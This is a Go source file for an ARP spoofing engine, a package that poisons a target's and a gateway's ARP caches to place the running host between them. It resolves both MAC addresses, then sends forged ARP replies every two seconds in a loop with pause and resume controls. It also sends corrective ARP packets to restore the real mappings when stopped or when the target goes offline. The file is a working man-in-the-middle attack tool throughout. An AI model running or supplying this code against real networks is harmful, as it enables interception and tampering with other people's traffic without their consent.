package spoofer

import (
	"encoding/binary"
	"fmt"
	"log"
	"net"
	"sync"
	"time"

	"github.com/google/gopacket/pcap"
)

const (
	// Reject-all BPF filter for the TX-only spoofer handle so the kernel drops
	// RX frames immediately instead of cloning every NIC packet into an unread ring.
	txOnlyBPFFilter  = "less 0"
	txOnlySnapLen    = 64
	txOnlyBufferSize = 64 * 1024
)

func openTXOnlyHandle(interfaceName string) (*pcap.Handle, error) {
	inactive, err := pcap.NewInactiveHandle(interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to create pcap handle: %w", err)
	}
	defer inactive.CleanUp()

	if err := inactive.SetSnapLen(txOnlySnapLen); err != nil {
		return nil, fmt.Errorf("failed to set snaplen: %w", err)
	}
	if err := inactive.SetPromisc(false); err != nil {
		return nil, fmt.Errorf("failed to disable promiscuous mode: %w", err)
	}
	if err := inactive.SetTimeout(pcap.BlockForever); err != nil {
		return nil, fmt.Errorf("failed to set timeout: %w", err)
	}
	if err := inactive.SetBufferSize(txOnlyBufferSize); err != nil {
		return nil, fmt.Errorf("failed to set buffer size: %w", err)
	}

	handle, err := inactive.Activate()
	if err != nil {
		return nil, fmt.Errorf("failed to open pcap handle: %w", err)
	}
	if err := handle.SetBPFFilter(txOnlyBPFFilter); err != nil {
		handle.Close()
		return nil, fmt.Errorf("failed to set tx-only BPF filter: %w", err)
	}
	return handle, nil
}

// Engine manages the ARP spoofing lifecycle.
type Engine struct {
	InterfaceName string
	TargetIP      net.IP
	GatewayIP     net.IP
	TargetMAC     net.HardwareAddr
	GatewayMAC    net.HardwareAddr
	HostMAC       net.HardwareAddr

	mu        sync.RWMutex // Guards paused + TargetMAC/GatewayMAC
	paused    bool
	handle    *pcap.Handle
	stopChan  chan struct{}
	isRunning bool
}

// NewEngine initializes the spoofing engine by resolving MAC addresses.
func NewEngine(targetIPStr, gatewayIPStr, interfaceName string) (*Engine, error) {
	targetIP := net.ParseIP(targetIPStr)
	gatewayIP := net.ParseIP(gatewayIPStr)
	if targetIP == nil || gatewayIP == nil {
		return nil, fmt.Errorf("invalid IP addresses")
	}

	// Get Host MAC
	iface, err := net.InterfaceByName(interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to get interface: %v", err)
	}

	// Resolve Target MAC
	fmt.Printf("Resolving Target MAC (%s)...\n", targetIPStr)
	targetMAC, err := GetMAC(targetIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve target MAC: %v", err)
	}
	fmt.Printf("Target MAC: %s\n", targetMAC)

	// Resolve Gateway MAC
	fmt.Printf("Resolving Gateway MAC (%s)...\n", gatewayIPStr)
	gatewayMAC, err := GetMAC(gatewayIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve gateway MAC: %v", err)
	}
	fmt.Printf("Gateway MAC: %s\n", gatewayMAC)

	return &Engine{
		InterfaceName: interfaceName,
		TargetIP:      targetIP,
		GatewayIP:     gatewayIP,
		TargetMAC:     targetMAC,
		GatewayMAC:    gatewayMAC,
		HostMAC:       iface.HardwareAddr,
		stopChan:      make(chan struct{}),
	}, nil
}

// Start begins the ARP spoofing loop in a background goroutine.
func (e *Engine) Start() error {
	var err error
	e.handle, err = openTXOnlyHandle(e.InterfaceName)
	if err != nil {
		return err
	}

	e.isRunning = true
	go e.spoofLoop()
	return nil
}

// Stop halts the spoofing loop and sends corrective ARP packets.
func (e *Engine) Stop() {
	if !e.isRunning {
		return
	}
	close(e.stopChan)
	e.isRunning = false

	// Allow the loop to exit
	time.Sleep(100 * time.Millisecond)

	e.cleanup()
	if e.handle != nil {
		e.handle.Close()
	}
}

func (e *Engine) spoofLoop() {
	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-e.stopChan:
			return
		case <-ticker.C:
			if e.IsPaused() {
				continue
			}
			if err := e.sendSpoofPackets(); err != nil {
				log.Printf("Error sending spoof packets: %v", err)
			}
		}
	}
}

// Pause suspends spoof packet emission (e.g. target confirmed offline).
// The loop keeps running so Resume takes effect immediately.
func (e *Engine) Pause() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if !e.paused {
		e.paused = true
		log.Println("Spoofer paused (target offline)")
	}
}

// Resume re-enables spoof packet emission.
func (e *Engine) Resume() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.paused {
		e.paused = false
		log.Println("Spoofer resumed (target back online)")
	}
}

// IsPaused reports whether spoof emission is currently suspended.
func (e *Engine) IsPaused() bool {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.paused
}

// UpdateTargetMAC replaces the cached target MAC (e.g. after the target
// reconnects with a different NIC / DHCP lease reuses the IP).
// Nil is ignored.
func (e *Engine) UpdateTargetMAC(mac net.HardwareAddr) {
	if mac == nil {
		return
	}
	e.mu.Lock()
	defer e.mu.Unlock()
	e.TargetMAC = mac
}

// Snapshot of the cached target MAC (locked read for cross-goroutine use).
func (e *Engine) GetTargetMAC() net.HardwareAddr {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.TargetMAC
}

// HealGateway restores the gateway's legitimate ARP mapping for the target
// (cached real TargetMAC -> TargetIP) with a short corrective burst.
// Called once when the target is declared offline so the poisoned gateway
// stops delivering the dead target's downlink to us immediately instead of
// waiting for its ARP entry to age out. No-op when the engine was never
// started (no pcap handle).
func (e *Engine) HealGateway() {
	e.mu.RLock()
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	gatewayIP := e.GatewayIP
	handle := e.handle
	e.mu.RUnlock()

	if handle == nil || targetMAC == nil || gatewayMAC == nil ||
		targetIP == nil || gatewayIP == nil {
		return
	}
	log.Printf("Healing gateway ARP for %s", targetIP)
	for i := 0; i < 3; i++ {
		if err := e.sendARP(targetMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
			log.Printf("Gateway heal failed: %v", err)
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
}

func (e *Engine) sendSpoofPackets() error {
	e.mu.RLock()
	hostMAC := e.HostMAC
	gatewayIP := e.GatewayIP
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	e.mu.RUnlock()

	// Tell Target that WE are the Gateway
	// SrcMAC: Host, SrcIP: Gateway -> DstMAC: Target
	if err := e.sendARP(hostMAC, gatewayIP, targetMAC, targetIP); err != nil {
		return err
	}

	// Tell Gateway that WE are the Target
	// SrcMAC: Host, SrcIP: Target -> DstMAC: Gateway
	if err := e.sendARP(hostMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
		return err
	}
	return nil
}

func (e *Engine) cleanup() {
	log.Println("Restoring network (Unspoofing)...")
	e.mu.RLock()
	targetMAC := e.TargetMAC
	gatewayMAC := e.GatewayMAC
	targetIP := e.TargetIP
	gatewayIP := e.GatewayIP
	e.mu.RUnlock()
	// Tell Target the REAL Gateway MAC
	for i := 0; i < 3; i++ {
		_ = e.sendARP(gatewayMAC, gatewayIP, targetMAC, targetIP)
		_ = e.sendARP(targetMAC, targetIP, gatewayMAC, gatewayIP)
		time.Sleep(100 * time.Millisecond)
	}
}

// buildARPFrame encodes an Ethernet+IPv4 ARP packet into a padded 60-byte
// Ethernet frame with zero heap allocations.
func buildARPFrame(op uint16, srcMAC net.HardwareAddr, srcIP net.IP, dstMAC, targetMAC net.HardwareAddr, dstIP net.IP) ([60]byte, error) {
	var frame [60]byte
	sIP := srcIP.To4()
	dIP := dstIP.To4()
	if len(srcMAC) != 6 || len(dstMAC) != 6 || len(targetMAC) != 6 || sIP == nil || dIP == nil {
		return frame, fmt.Errorf("invalid ARP address lengths")
	}
	// Ethernet header (14 bytes)
	copy(frame[0:6], dstMAC)
	copy(frame[6:12], srcMAC)
	binary.BigEndian.PutUint16(frame[12:14], 0x0806) // EtherType ARP
	// ARP header (28 bytes)
	binary.BigEndian.PutUint16(frame[14:16], 1)      // Hardware type: Ethernet
	binary.BigEndian.PutUint16(frame[16:18], 0x0800) // Protocol type: IPv4
	frame[18] = 6                                    // Hardware size
	frame[19] = 4                                    // Protocol size
	binary.BigEndian.PutUint16(frame[20:22], op)
	copy(frame[22:28], srcMAC)
	copy(frame[28:32], sIP)
	copy(frame[32:38], targetMAC)
	copy(frame[38:42], dIP)
	// Bytes 42..59 remain zero (60-byte minimum Ethernet frame padding).
	return frame, nil
}

func (e *Engine) sendARP(srcMAC net.HardwareAddr, srcIP net.IP, dstMAC net.HardwareAddr, dstIP net.IP) error {
	frame, err := buildARPFrame(2, srcMAC, srcIP, dstMAC, dstMAC, dstIP)
	if err != nil {
		return err
	}
	return e.handle.WritePacketData(frame[:])
}

